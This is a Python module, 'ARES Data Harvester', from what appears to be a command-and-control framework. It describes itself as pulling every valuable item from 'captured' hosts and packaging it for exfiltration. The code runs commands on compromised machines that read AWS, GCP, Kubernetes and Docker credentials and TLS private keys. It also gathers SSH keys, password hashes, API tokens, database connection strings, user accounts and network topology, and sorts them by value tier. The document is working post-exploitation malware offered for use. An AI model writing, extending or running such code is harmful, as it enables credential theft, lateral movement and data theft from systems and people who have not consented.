"""ARES - Data Harvester (Intelligence Extraction)
=============================================
After the Network Iterator captures hosts, the Data Harvester
extracts every piece of valuable data from every captured machine
and packages it for exfiltration.

WHAT IT HARVESTS:
  Tier 1 (Critical):
    - SSH private keys (lateral movement)
    - Password hashes and plaintext creds
    - API keys, tokens, secrets
    - Database dumps
    - Cloud credentials (AWS, GCP, Azure)

  Tier 2 (High Value):
    - Configuration files (with connection strings)
    - Source code (application source)
    - Encryption keys and certificates
    - Kubernetes configs and secrets
    - Docker environment variables

  Tier 3 (Intelligence):
    - Network topology data
    - User accounts and permissions
    - Service configurations
    - Cron jobs and automation scripts
    - Email/communication data

OUTPUT:
  All harvested data is packaged as a JSON manifest + file archive.
  The manifest links each piece of data to the host it came from
  and classifies it by value tier.

USAGE:
  harvester = DataHarvester()
  harvester.add_host(ip, exec_fn, recon_report)
  harvest = await harvester.harvest_all()
  print(f'Harvested {harvest["total_items"]} items from {harvest["hosts"]} hosts')
"""

from __future__ import annotations
import asyncio
import json
import re
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable, Optional

from c2.post_recon import ReconReport


@dataclass
class HarvestItem:
    """A single piece of harvested data."""
    host: str                   # Which host it came from
    tier: int                   # 1=critical, 2=high, 3=intelligence
    category: str               # 'ssh_key', 'password', 'api_key', 'config', etc.
    description: str            # Human-readable description
    content: str                # The actual data (or path to file)
    source_path: str = ""       # Where on the host it was found
    timestamp: float = field(default_factory=time.time)

    def to_dict(self) -> dict:
        return self.__dict__


class DataHarvester:
    """Extracts valuable data from all captured hosts.

    Processes each captured host's recon report and exec_fn to
    find and extract every piece of valuable data. Results are
    organized by tier (critical/high/intelligence) and category.
    """

    def __init__(self, output_dir: str = "data/harvest"):
        self.output_dir = Path(output_dir)
        self.output_dir.mkdir(parents=True, exist_ok=True)
        self.hosts: list[dict] = []     # [{ip, exec_fn, recon}]
        self.items: list[HarvestItem] = []

    def add_host(self, ip: str, exec_fn: Callable, recon: ReconReport):
        """Register a captured host for harvesting.

        Args:
            ip: The host's IP address
            exec_fn: Function to run commands on this host
            recon: The ReconReport from PostRecon
        """
        self.hosts.append({
            'ip': ip,
            'exec_fn': exec_fn,
            'recon': recon,
        })

    async def harvest_all(self) -> dict:
        """Harvest data from all registered hosts.

        Runs harvesting on each host in parallel for speed.
        Returns a summary dict with total counts and items.
        """
        start = time.time()

        # Harvest each host
        tasks = [self._harvest_host(h['ip'], h['exec_fn'], h['recon'])
                 for h in self.hosts]
        await asyncio.gather(*tasks)

        # Save manifest
        manifest = {
            'timestamp': time.time(),
            'duration': time.time() - start,
            'hosts_harvested': len(self.hosts),
            'total_items': len(self.items),
            'by_tier': {
                1: len([i for i in self.items if i.tier == 1]),
                2: len([i for i in self.items if i.tier == 2]),
                3: len([i for i in self.items if i.tier == 3]),
            },
            'by_category': {},
            'items': [i.to_dict() for i in self.items],
        }

        # Count by category
        for item in self.items:
            manifest['by_category'][item.category] = \
                manifest['by_category'].get(item.category, 0) + 1

        # Save to disk
        with open(self.output_dir / 'harvest_manifest.json', 'w') as f:
            json.dump(manifest, f, indent=2)

        return manifest

    async def _harvest_host(self, ip: str, exec_fn: Callable, recon: ReconReport):
        """Harvest all data from one host."""

        # ── Tier 1: Critical credentials ──
        # These enable further access and lateral movement

        # SSH keys from recon
        for key in recon.ssh_keys:
            self.items.append(HarvestItem(
                host=ip, tier=1, category='ssh_key',
                description=f'SSH private key ({key.get("type", "unknown")})',
                content=key.get('content', ''),
                source_path=key.get('path', ''),
            ))

        # Password hashes
        for pwd in recon.passwords:
            self.items.append(HarvestItem(
                host=ip, tier=1, category='password_hash',
                description=f'Password hash for {pwd.get("user", "unknown")}',
                content=pwd.get('hash', ''),
                source_path=pwd.get('source', ''),
            ))

        # Tokens and API keys
        for tok in recon.tokens:
            self.items.append(HarvestItem(
                host=ip, tier=1, category='api_key',
                description=f'Token/key: {tok.get("name", "unknown")}',
                content=tok.get('value', ''),
                source_path=tok.get('source', ''),
            ))

        # Database credentials
        for db in recon.database_creds:
            self.items.append(HarvestItem(
                host=ip, tier=1, category='database_cred',
                description=f'Database connection string',
                content=db.get('connection_string', ''),
                source_path=db.get('file', ''),
            ))

        # Config file secrets
        for secret in recon.config_secrets:
            self.items.append(HarvestItem(
                host=ip, tier=1, category='config_secret',
                description=f'Secret from config file',
                content=secret.get('value', ''),
                source_path=secret.get('file', ''),
            ))

        # ── Tier 2: High-value files ──
        # These contain valuable intelligence

        # Try to grab cloud credentials
        async def _try_grab(cmd, category, desc, tier=2):
            try:
                result = await asyncio.wait_for(exec_fn(cmd), timeout=10)
                if result and len(str(result).strip()) > 5:
                    self.items.append(HarvestItem(
                        host=ip, tier=tier, category=category,
                        description=desc,
                        content=str(result).strip()[:500],
                    ))
            except Exception:
                pass

        # Cloud credentials
        await _try_grab('cat ~/.aws/credentials 2>/dev/null', 'aws_creds', 'AWS credentials', 1)
        await _try_grab('cat ~/.aws/config 2>/dev/null', 'aws_config', 'AWS config')
        await _try_grab('cat ~/.kube/config 2>/dev/null', 'kube_config', 'Kubernetes config', 1)
        await _try_grab('cat ~/.docker/config.json 2>/dev/null', 'docker_config', 'Docker registry auth')
        await _try_grab('cat ~/.gcloud/credentials.db 2>/dev/null', 'gcp_creds', 'GCP credentials', 1)

        # TLS certificates and keys
        await _try_grab('find /etc/ssl /etc/pki -name "*.key" 2>/dev/null | head -5',
                        'tls_keys', 'TLS private key paths')
        await _try_grab('cat /etc/ssl/private/*.key 2>/dev/null | head -20',
                        'tls_key_content', 'TLS private key', 1)

        # Application source code
        await _try_grab('find /var/www /opt /app -name "*.py" -o -name "*.php" -o -name "*.js" 2>/dev/null | head -20',
                        'source_files', 'Application source code paths')

        # ── Tier 3: Intelligence ──
        # System configuration and topology data

        # Network data (already in recon)
        self.items.append(HarvestItem(
            host=ip, tier=3, category='network_map',
            description=f'Network topology: {len(recon.internal_hosts)} internal hosts',
            content=json.dumps({
                'interfaces': recon.interfaces[:5],
                'routes': recon.routes[:5],
                'internal_hosts': recon.internal_hosts,
                'arp': recon.arp_table[:10],
            }),
        ))

        # User accounts
        self.items.append(HarvestItem(
            host=ip, tier=3, category='user_accounts',
            description=f'{len(recon.users)} system users',
            content=json.dumps(recon.users[:20]),
        ))

        # Running services
        self.items.append(HarvestItem(
            host=ip, tier=3, category='services',
            description=f'{len(recon.running_services)} running services',
            content=json.dumps(recon.running_services[:20]),
        ))

    def get_summary(self) -> str:
        """Get a human-readable summary of harvested data."""
        lines = [
            f'Hosts harvested: {len(self.hosts)}',
            f'Total items: {len(self.items)}',
            f'  Tier 1 (Critical): {len([i for i in self.items if i.tier == 1])}',
            f'  Tier 2 (High):     {len([i for i in self.items if i.tier == 2])}',
            f'  Tier 3 (Intel):    {len([i for i in self.items if i.tier == 3])}',
        ]
        # Count by category
        cats = {}
        for i in self.items:
            cats[i.category] = cats.get(i.category, 0) + 1
        for cat, count in sorted(cats.items(), key=lambda x: -x[1]):
            lines.append(f'    {cat}: {count}')
        return '\n'.join(lines)
